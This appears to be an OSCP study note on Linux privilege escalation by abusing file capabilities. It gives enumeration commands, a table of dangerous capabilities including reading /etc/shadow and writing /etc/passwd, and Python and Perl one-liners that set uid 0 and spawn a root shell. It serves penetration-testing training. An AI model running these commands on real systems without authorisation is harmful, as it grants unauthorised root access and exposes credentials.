---
title: Linux capabilities abuse
description: Enumerate file capabilities and abuse dangerous ones (cap_setuid,
  cap_dac_read_search, cap_sys_admin) to escalate without a full SUID bit.
tags:
  - oscp
  - techniques
  - linux
  - privilege-escalation
  - capabilities
  - gtfobins
---

# Linux capabilities abuse

[[OSCP/04-Linux-Escalation/README|Phase guide]] · [[OSCP/04-Linux-Escalation/Linux-Privilege-Escalation|Privesc overview]]

Capabilities split root's power into units a binary can hold without being SUID-root. A binary with the right capability grants exactly that privilege — often enough for a full escalation.

## Enumerate

```bash
/usr/sbin/getcap -r / 2>/dev/null      # all files with capabilities
capsh --print                          # capabilities of the current shell
```

## Dangerous capabilities

| Capability | Abuse |
|------------|-------|
| `cap_setuid` | Set uid 0, then spawn a root shell |
| `cap_dac_read_search` | Read any file, bypassing permission checks (`/etc/shadow`, SSH keys) |
| `cap_dac_override` | Write any file (e.g. append a root user to `/etc/passwd`) |
| `cap_sys_admin` | Broad admin ops — frequently a full escape |
| `cap_sys_ptrace` | Attach to and inject into privileged processes |

## Examples

```bash
# cap_setuid on an interpreter (GTFOBins "Capabilities")
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash -p")'
/usr/bin/perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash";'

# cap_dac_read_search -> read protected files
getcap /usr/bin/tar    # if cap_dac_read_search, read files you normally cannot
```

Check each capability-bearing binary on [GTFOBins](https://gtfobins.github.io/) under **Capabilities**. A capability is a hypothesis until you demonstrate the privileged action (`id` as root, or the protected file read). Record the binary, its capability, and the outcome.
